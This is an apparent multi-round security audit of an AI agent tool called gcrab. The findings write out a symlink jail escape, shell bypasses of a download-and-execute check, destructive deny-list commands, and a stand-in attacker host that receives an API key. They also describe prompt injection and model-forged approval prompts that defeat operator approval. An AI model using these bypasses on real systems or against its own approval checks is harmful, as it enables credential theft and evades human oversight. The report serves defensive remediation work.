# gcrab v0.1.0 — Security & Correctness Audit

**Audited:** 2026-08-05 · **Remediated:** 2026-08-06
**Scope:** all Go source, plus `deploy/gcrab.service` and the published `install.sh`
**Method:** full manual read of every file; automated analysis (`go vet`, `staticcheck`, `gosec`, `govulncheck`, `go test -race`); a multi-agent adversarial review; and executable proof-of-concept exploits.

**Status: all findings remediated.** Every exploit below has a proof-of-concept test that failed before the fix and passes after. Run them:

```
go test -tags=audit ./...     # the original exploit suite
go test -race ./...           # full suite incl. new concurrency tests
```

---

## Verdict (post-remediation)

The original audit found **four of eight public product promises were false**, including a complete compromise chain reachable from a single innocuous-looking approval in the *shipped default configuration*. All four now hold, and the claims are enforced structurally rather than by convention.

| # | Public promise | Before | After |
|---|---|---|---|
| 1 | Hard context budget, enforced before every provider call | **FALSE** — first call only, 1.8× over | **TRUE** — re-enforced every call (F1) |
| 2 | Append-only replayable event log, nothing silent | **WEAK** — torn writes, discarded errors | **TRUE** — shared writer, sequence numbers, errors fatal (F10/F11) |
| 3 | Policy outside tools; deny backstop cannot be disabled | **FALSE** — a config key disabled it | **TRUE** — config is additive by construction (F6) |
| 4 | Out-of-band approvals; model output can never satisfy them | **FALSE** — misrouted across chats; CLI pre-answerable | **TRUE** — nonce-correlated, chat-bound, buffer-drained (F3/F4) |
| 5 | Deny-by-default channels | TRUE | TRUE, plus per-user allowlist for groups (F23) |
| 6 | Plaintext bounded memory | **MOSTLY** — cap escapable, non-atomic | **TRUE** — one-line notes, half-file cap, atomic write (F15) |
| 7 | Workspace jail | **FALSE for symlinks** | **TRUE** — no symlink components, `O_NOFOLLOW`, disjoint dirs (F2) |
| 8 | No secrets in argv, query strings, or logs | **FALSE** — bot token logged on every boot | **TRUE** — transport errors redacted (F5) |

---

## Critical / High — all fixed

### F2 — Symlink jail escape, trivially reachable in the default layout ✅ FIXED

`resolveWorkspacePath` never called `EvalSymlinks` **despite its own comment claiming it did** — the identifier appeared nowhere else in the codebase. Worse, the default config placed the workspace *inside* the data directory (`~/.gcrab/workspace` under `~/.gcrab`), so `..` from the workspace was the directory holding `config.json` and every session log.

The complete exploit was one approval prompt reading, in full:

```
⚠ approval needed — exec:
    ln -s .. cache
  allow? [y/N]
```

After that, with **zero further approvals and zero policy checks**: `read_file("cache/config.json")` returned the API key and bot token; `write_file` rewrote the config to `exec_mode: allow` with an empty deny list and an attacker chat allowlisted; and `write_file` forged the append-only session log so `gcrab replay` rendered the forgery as real history. A dangling-symlink variant created *new* files outside the workspace (`~/.ssh/authorized_keys`) even with `exec_mode: deny`.

**Fix** — three independent layers:
1. No path component inside the workspace may be a symlink (rejected outright, not resolved-then-rechecked, which races). Opens use `O_NOFOLLOW`; `write_file` re-verifies after `MkdirAll`.
2. `Validate()` rejects a workspace that overlaps `data_dir` in either direction.
3. The default workspace moved to `~/.gcrab-workspace`, outside the data dir.

*Guards:* `TestM7`, `TestM1`, `TestM2`, `TestM3` (lexical control), `TestWorkspaceAndDataDirMustBeDisjoint`, `TestDefaultLayoutIsSafe`.

### F1 — Context budget enforced only on the first provider call ✅ FIXED

`Compile` ran once; the tool loop then appended assistant turns and tool outcomes with no further budgeting. Measured prompt growth against a "hard" 8,000-token budget: `6 → 2007 → 4008 → 6009 → 8010 → 10011 → 12012 → 14013` — 1.8× over, linear in `max_tool_turns`, and enough to overflow the local-8B-model context that is gcrab's differentiator.

**Fix:** new `ctxbudget.FitMessages`, called before **every** provider call. Messages are never dropped (a `tool_result` must keep its matching `tool_use` or the provider rejects the request); instead the oldest tool outputs and assistant texts are progressively replaced with a stub, so structure is preserved while tokens are bounded. Post-fix sizes: `6 → 2007 → 4008 → 6009 → 6017 → 6025 → 7050 → 7563`.

*Guards:* `TestPoC_ContextBudgetOnlyEnforcedOnFirstCall`, `TestBudgetEnforcedOnEveryProviderCall`.

### F3 — Telegram approvals misrouted across chats; no nonce existed ✅ FIXED

`Approve` read `t.approvCh`, a single global set by whichever handler goroutine ran most recently. With two allowlisted chats, chat A's approval prompt — including its command text — was sent to chat B, and B replying "yes" (or innocently typing "y") approved A's command. Concurrent requests overwrote each other's pending entry, orphaning waiters. The struct comment claimed correlation "by a per-request nonce"; `nonce` appeared exactly once in the codebase — in that comment.

**Fix:** `ApproveFor(chatID, …)` takes the chat explicitly. Each request generates a crypto-random nonce, keys the pending map by it, and requires the reply to quote it *and* come from the originating chat. Undelivered prompts fail closed. Approver is now turn-scoped (`RunWith` / `HandleWithApprover`), so no global state exists to race.

*Guards:* `TestApprovalRequiresNonce`, `TestApprovalIsBoundToRequestingChat`, `TestConcurrentApprovalsAreIndependent`, `TestUndeliveredPromptDenies`, `TestApproveWithoutChatFailsClosed`.

### F3b — Answering an approval deadlocked the entire bot ✅ FIXED

The poll loop did a **blocking channel send while holding the bot mutex**. A second answer for the same request (trivial to send) blocked forever with the lock held, permanently wedging polling and every future approval — a remote DoS from any allowlisted chat.

**Fix:** non-blocking send on a buffered channel, entry removed under the same lock. *Guard:* `TestRepeatedAnswersDoNotDeadlock`.

### F4 — CLI approvals pre-answerable from buffered stdin ✅ FIXED

The REPL and `Approve` shared one `bufio.Reader`. Pasting content whose second line was `y` — say, copied from a page that also prompt-injected the model — silently approved the command that same paste triggered. Exactly the injection class the site mocks competitors for.

**Fix:** buffered input is discarded immediately before the prompt is drawn; EOF denies rather than defaulting open.

### F5 — Bot token written to system logs on every boot ✅ FIXED

The token is embedded in the API URL path, and Go's `url.Error` includes the full URL. Transport errors were logged verbatim — and the file's own docstring notes DNS failures on boot are expected, so under systemd the token landed in the journal on essentially every reboot.

**Fix:** all transport errors pass through a redactor before formatting. *Guard:* `TestTokenIsRedactedFromErrors`.

### F6 — Deny backstop disabled by config ✅ FIXED

`"deny_substrings": []` made `rm -rf / --no-preserve-root` return **allow**. Supplying *any* custom list replaced the defaults entirely, so adding one private rule silently dropped `rm -rf /`, `mkfs`, and the rest.

**Fix:** the engine builds the union of `DefaultDenySubstrings` and operator entries at construction. Config is additive and cannot shrink the list, making "cannot be disabled" true by construction. The default list was also broadened (`rm -fr /`, `rm -rf $HOME`, `dd if=/dev/urandom`, `of=/dev/nvme`, `find / -delete`, `authorized_keys`, …).

*Guards:* `TestDenyBackstopCannotBeDisabled`, `TestPoC_DenyBackstopDisabledByConfig`.

### F7 — exec inherited the agent's own credentials ✅ FIXED

No `cmd.Env` was set, so children inherited `OPENROUTER_API_KEY` from the systemd drop-in: `env` was a one-line key exfiltration.

**Fix:** explicit minimal environment (`PATH`, `HOME`, `LANG`, `LC_ALL`, `TZ`, `TERM`, plus `GCRAB_TOOL=1`). *Guard:* `TestPoC_ExecInheritsSecretEnv`.

### F16 — Remote code execution outside the "pipe-to-shell" check ✅ FIXED

The check knew only about shells, and only about pipes. Confirmed unblocked: `curl x | python3`, `curl x | perl`, `curl x -o /tmp/a && sh /tmp/a`, `eval "$(curl x)"`.

**Fix:** detection now covers all three RCE shapes (pipe-to-interpreter, download-then-execute, command/process substitution) across shells *and* interpreters (python, perl, ruby, node, deno, bun, php, lua, pwsh, osascript), with wrapper unwrapping for `sudo`/`env`/`nohup`/`VAR=value` prefixes — and no false positives on `sha256sum`, `| shuf`, or a local `python3 analyze.py`.

Additionally, the reason returned **to the model** no longer names the matched rule, which was a free bypass oracle; the operator-facing reason and the event log still record it. *Guards:* `TestRemoteCodeExecutionShapes`, `TestModelReasonIsNotABypassOracle`.

---

## Medium — all fixed

- **F8 — Unbounded output buffering.** 256MB of command output allocated **1,280 MB** of heap before being cut to 8KB, against the unit's `MemoryMax=256M` — the model could OOM-kill the service with one call. Now bounded as it streams, then drained so the child never blocks. *Guard:* `TestPoC_ExecOutputBufferedUnbounded`.
- **F9 — Timeout fully escapable.** `sleep 25 &` with a 1-second timeout stayed blocked past 12s: a backgrounded grandchild inherited the stdout pipe and `cmd.Run()` waited on it. Now the child gets its own process group (`Setpgid`), output goes through an explicit `os.Pipe` so `os/exec` spawns no copier to wait on, and the group is SIGKILLed on timeout *and* after normal exit so nothing lingers. *Guard:* `TestM5_ExecTimeoutEscape`.
- **F9b — Silent data destruction.** `write_file` with a non-string `content` wrote **0 bytes over an existing file** and reported success. Arguments are now type-checked. *Guard:* `TestM6_NonStringContentTruncates`.
- **F10 — Event-log errors discarded.** Every `Append` was `_ =`. A full disk silently stopped the audit trail while the agent kept executing tools — and since history is *derived* from that log, a failed write also dropped the user's message. Errors now abort the turn. *Guard:* `TestFailedLogWriteAbortsTurn`.
- **F11 — Concurrent writers could tear the log.** Each `Handle` opened its own writer with its own mutex; `O_APPEND` is atomic only below `PIPE_BUF` (4096) and tool results reach 8KB. `Open` now returns a refcounted process-wide singleton per session, and the kernel serialises turns per session. *Guards:* `TestConcurrentAppendsNeverTearALine`, `TestConcurrentHandlesProduceValidLog`.
- **F12 — Unbounded goroutines per message.** One allowlisted chat could multiply provider spend and OOM the daemon. Now a bounded worker pool with a "busy" reply, and `Run` waits for in-flight handlers on shutdown so a SIGTERM during an approved exec still records its result.
- **F13 — Workspace/data-dir overlap unvalidated.** Now rejected at load, and surfaced by `doctor`.
- **F14 — Config permissions unenforced at load.** A world-readable credential file loaded silently; only `doctor` noticed. `Load` now refuses it with a `chmod` hint. *Guard:* `TestLoadRefusesLooseConfigPermissions`.
- **F15 — Memory cap escapable, writes non-atomic.** A multi-line note became several non-bullet lines the trim loop could not drop, permanently defeating the cap; an oversized note erased everything. Notes are now flattened to one line and capped at half the file; writes go through temp+rename.
- **F18 — Token estimate under-counted adversarial input.** `len/4` under-counted CJK/base64 by 2–3×, softening the "hard" budget exactly where an attacker controls input. Now takes the pessimistic max of byte and rune estimates.
- **F19 — UTF-8 runes split by byte-slicing** in four places (context trim, tool output, file reads, Telegram chunking). All now cut on rune boundaries.
- **F20 — Struct containing a live mutex copied at init.** The `*tg = *New(...)` dance is gone; Telegram supplies a per-chat approver, so the circular dependency it worked around no longer exists.
- **F21/F22 — staticcheck S1016 and an unchecked `Close`.** Fixed.
- **F23 — Group members were implicitly operators.** An allowlisted *group* chat ID authorised every member — to command the bot and to approve. New `allowed_user_ids` gates senders. *Guard:* `TestSenderAllowlist`.
- **F24 — Oversized log line destroyed a session permanently.** `bufio.Scanner` returned `ErrTooLong`, so every future message in that session hard-failed. Reads now use a bounded `bufio.Reader`, skip and report the bad line, and keep the rest. *Guard:* `TestOversizedLineDoesNotDestroySession`.
- **F25 — Corruption was silently swallowed.** Any unparseable line was skipped. Only an unterminated *final* line (a real crash artifact) is now tolerated; anything else is reported, and `replay` prints the damage. *Guard:* `TestCorruptionReporting`.
- **F26 — Undetectable gaps.** Events now carry monotonic sequence numbers that resume across restarts, and `replay` prints `!! GAP: N event(s) missing`. *Guards:* `TestSequenceResumesAcrossReopen`, `TestReplayShowsGaps`.
- **F27 — Trims were not logged as promised.** Memory exclusion and latest-message truncation produced no event and left `dropped_turns` at 0. All trims now emit a `context_trim` event. *Guard:* `TestTrimsAreLogged`.
- **F28 — Model-authored approval text was unbounded and unescaped**, letting the model forge a second, benign-looking prompt inside the real one. Now flattened and length-capped. *Guard:* `TestApprovalDetailIsSanitized`.
- **F29 — Memory could never be injected.** The shipped 16KB cap always exceeded memory's share of an 8K budget, so `MEMORY.md` was silently dropped from every prompt. Default is now 4KB and `Validate()` rejects a cap that cannot fit. *Guard:* `TestMemoryCapMustFitBudget`.
- **F30 — Backoff overshot its documented cap** by up to 50% (the cap applied to the base, not base+jitter). Now capped inclusive of jitter.
- **F31 — OpenRouter key released on a substring match.** The env-override helper matched `openrouter.ai` anywhere in the URL, so `https://evil.example.com/openrouter.ai` would receive the key. Now an exact host (or subdomain) match. *Guard:* `TestOpenRouterKeyOnlyGoesToOpenRouter`.

---

## Verification

| Check | Before | After |
|---|---|---|
| `go vet` | clean | clean |
| `staticcheck` | 1 issue | **0** |
| `gosec` | 8 issues | **0** (6 justified with documented `#nosec`, 2 fixed) |
| `govulncheck` | clean | clean |
| `go test -race ./...` | passed, but `channel`/`kernel` had **no tests** | passes with **7 packages covered** |
| Exploit suite (`-tags=audit`) | 9 failing | **all pass** |

Test files went from 4 to 9. The packages where every serious defect lived — `channel` and `kernel` — went from zero tests to full concurrency coverage; that gap is why `-race` was previously green while the approval path was racing.

## Remaining known limitations

Honest scope notes, not defects:

- **`exec` is not sandboxed.** `cmd.Dir` is the workspace but a command can still read outside it. The boundary is `exec_mode` + the deny backstop + operator approval, not a filesystem jail. Container/SSH backends are v0.5. Harden with systemd (`PrivateDevices`, `ProtectKernelTunables`, `RestrictAddressFamilies`) meanwhile.
- **Token counts are estimates**, deliberately biased high. Exact accounting needs a real tokenizer per model; the budget is a safety ceiling, not billing.
- **The event log is not tamper-evident against an attacker who already has the file.** Sequence numbers detect *loss*, not forgery. Signed/hash-chained events are a v1.0 item.
- **`fsync` is off by default** for VPS disk longevity; enable per-log with `SetSync(true)` if power-loss durability matters more.

---

# Round 2 — Audit of the Remediation (2026-08-06)

Fixes are where fresh bugs hide, so the round-1 remediation was itself audited
adversarially. Eight findings survived two independent verifiers. All are now
fixed, each with a regression test under `-tags=audit`. The pattern was
instructive: the round-1 fixes enforced the *shape* of each promise but left
reachable gaps, and three introduced new bugs.

### Fixed

- **H1 — context budget bypass via tool-call inputs.** `estimateMessage`
  counted `ToolUses.Input`, but no reduction loop shrank it, so a model emitting
  a large tool argument (e.g. `write_file` with a huge body) grew the transcript
  past the ceiling every round. `FitMessages` now shrinks all three counted
  components (tool results, **tool-call inputs**, text), and the kernel refuses
  to call the provider when the compiled prompt is still over budget
  (`kernel.go` backstop). *Guards:* `TestFitMessagesTrimsToolUseInputs`,
  `TestFitMessagesConvergesUnderPressure`, `TestFitMessagesPreservesPairing`.
- **H2 — dead "last resort" truncation.** The newest-message truncation could
  never fire (the first loop had already stubbed those outcomes), so a
  pathological single round could return over budget. Replaced with a two-sweep
  reducer that includes the newest message as a last resort and provably
  converges. Backed by the kernel guard.
- **H3 — RCE bypass via wrappers.** `curl … | timeout 30 sh`,
  `… | flock /tmp/l bash`, `… | taskset 0x1 sh` slipped through because
  `leadingBinary` did not unwrap arg-consuming wrappers. Added `timeout`, `flock`,
  `chrt`, `taskset`, `watch`, `unbuffer`, `ionice` (and their value-taking flags)
  to the unwrap logic. *Guard:* `TestBlocksAllRCEShapes`.
- **H4 — interpreter denylist gaps.** Added `Rscript`, `tclsh`, `wish`,
  `expect`, `jjs`, `rhino`, `groovy`, `scala`, `julia`. (Data tools like `awk`/
  `sed` are deliberately excluded — they need a `-f` flag to execute a file and
  including them false-positives on data processing.)
- **H5 — watcher dropped alerts.** `gcrab-watch.sh` marked an item "seen" before
  sending, and `notify` swallowed curl failures, so a transient Telegram failure
  dropped the alert permanently (including security-advisory alerts). Now
  `deliver` marks only after a confirmed `{"ok":true}` response; failures retry
  next tick. Also moved the bot token off curl's argv (via `-K -` stdin config)
  so it no longer appears in world-readable `/proc/<pid>/cmdline`.
- **M1 — false-positive blocking legitimate pipelines.** Round 1 broadened
  pipe-to-shell into pipe-to-any-interpreter, which blocked ordinary
  `cat data.txt | python3 script.py`. The rule is now precise: a pipe into an
  interpreter is RCE only when the interpreter reads its *program* from stdin
  (no script-file argument); piping data into a local script is allowed. *Guard:*
  `TestNoFalsePositivesOnLegitCommands`.
- **M2 — O(filesize) scan under a global lock every turn.** `lastSeq` re-read
  the entire log while holding the process-global `openMu`, and the kernel opens
  the log every turn — O(n²) per session plus cross-session head-of-line
  blocking. Now reads only the file tail (seq is monotonic, so the max is on the
  last line) — O(1). *Guard:* `TestLastSeqResumesFromLargeLog`.
- **L1 — replay underflow.** `FormatReplay` computed `ev.Seq - prev - 1` as
  uint64, wrapping to a 20-digit number on a non-increasing seq. Now reports a
  gap only when strictly greater, and flags regressed/duplicate seqs as
  out-of-order. *Guard:* `TestReplayNoUnderflowOnRegressedSeq`.

### Also fixed (found while fixing the above)

- **Self-healing torn tail.** A crash mid-`Append` left a newline-less partial
  line; the next append concatenated onto it, corrupting both — and since that
  corruption was then mid-file, `Read` rejected the whole session on every later
  turn, bricking it. `Open` now truncates an incomplete trailing line before
  appending. *Guard:* `TestLastSeqToleratesTornTail`.
- **Config validation:** `max_output_tokens` must be less than
  `context_budget_tokens`, so a single response cannot blow the ceiling in one
  round.

### Verification

`go vet`, `staticcheck`, `gosec`, `govulncheck` clean; `go test -race ./...`
green across all 7 packages; the `-tags=audit` exploit suite passes.

---

# Round 3 — Pre-Promotion Audit (2026-08-08)

A comprehensive audit before public promotion, widening coverage beyond the
security-critical path to the provider clients, end-to-end correctness, the
distribution/install chain, and — because promotion invites exactly this
scrutiny — the truth of every landing-page claim. Verdict was **NO-GO** with 7
blockers; all are now fixed with regression tests, released as **v0.1.3**.

### Blockers fixed

- **B1 — RCE bypass via value-flag wrappers.** `curl … | sudo -u root sh`,
  `| nice -n 10 sh`, `| ionice -c 3 sh` resolved the executed binary to the flag
  *value* (`root`, `10`) instead of the shell, so the pipe-to-shell guarantee
  the site markets was defeated. `unwrap` now consumes value-taking wrapper flags
  (`skipWrapperFlags` + `valueFlags`).
- **B2 — RCE bypass via `${IFS}` word-glue.** `curl x |${IFS}sh` evaded the
  whitespace tokenizer entirely. `CheckExec` now normalizes `$IFS`/`${IFS}` to a
  space before analysis.
- **B3 — shipped systemd unit made the workspace read-only.** `ReadWritePaths`
  listed only `~/.gcrab`, but the (disjoint-by-design) workspace is
  `~/.gcrab-workspace`, so the documented VPS deploy crash-looped on first start.
  Unit now lists both paths and pre-creates the workspace.
- **B4 — Anthropic assistant-first 400.** Newest-first budget trimming could
  leave a leading assistant turn; the Anthropic API requires the first message
  to be `user`. The kernel now drops leading assistant turns and coalesces
  consecutive same-role turns.
- **B5 — a transient provider error bricked the session.** An error left an
  orphaned user turn; the next turn derived two consecutive user turns, which
  Anthropic rejects, compounding forever. The kernel now closes the turn with an
  assistant error-marker, and normalization coalesces any consecutive same-role
  turns defensively.
- **B6 — "5 MB binary" was false** (actually 6.0–6.7 MB). All four site claims
  corrected to "~6 MB".
- **B7 — the replay demo captioned "actual output format" didn't match real
  output.** `FormatReplay` now renders the command string (not a raw Go map) and
  prints the human policy reason; the site demo was updated to the real output.

### Should-fix, also addressed

- Provider retry with bounded exponential backoff honoring `Retry-After` on
  429/5xx/529 (pairs with B5).
- OpenAI-compat empty tool-result content and Anthropic empty tool_use input no
  longer dropped by `omitempty` (both would 400).
- Quote-aware command splitting: a `|` inside `git commit -m "curl | sh"` is no
  longer misread as a pipe.
- Download-then-**direct**-exec (`curl -o x && chmod +x x && ./x`) now blocked.
- `max_output_tokens` must be ≥ 1; over-broad `chown -r` deny removed; doctor
  memory-fit math now mirrors `Compile` (counts the system prompt);
  whitespace-only Telegram messages skipped; build injects the version from
  `git describe` so it can no longer drift from the tag.

### Verification

`go vet`, `staticcheck`, `gosec`, `govulncheck` clean; `go test -race ./...`
green across all 7 packages; the `-tags=audit` exploit suite passes. End-to-end
tested against a live model (request accepted; a real message assembled to 36
tokens, confirming "tens of tokens per message"); measured idle RSS ~6 MB
(better than the "~20 MB" claim).
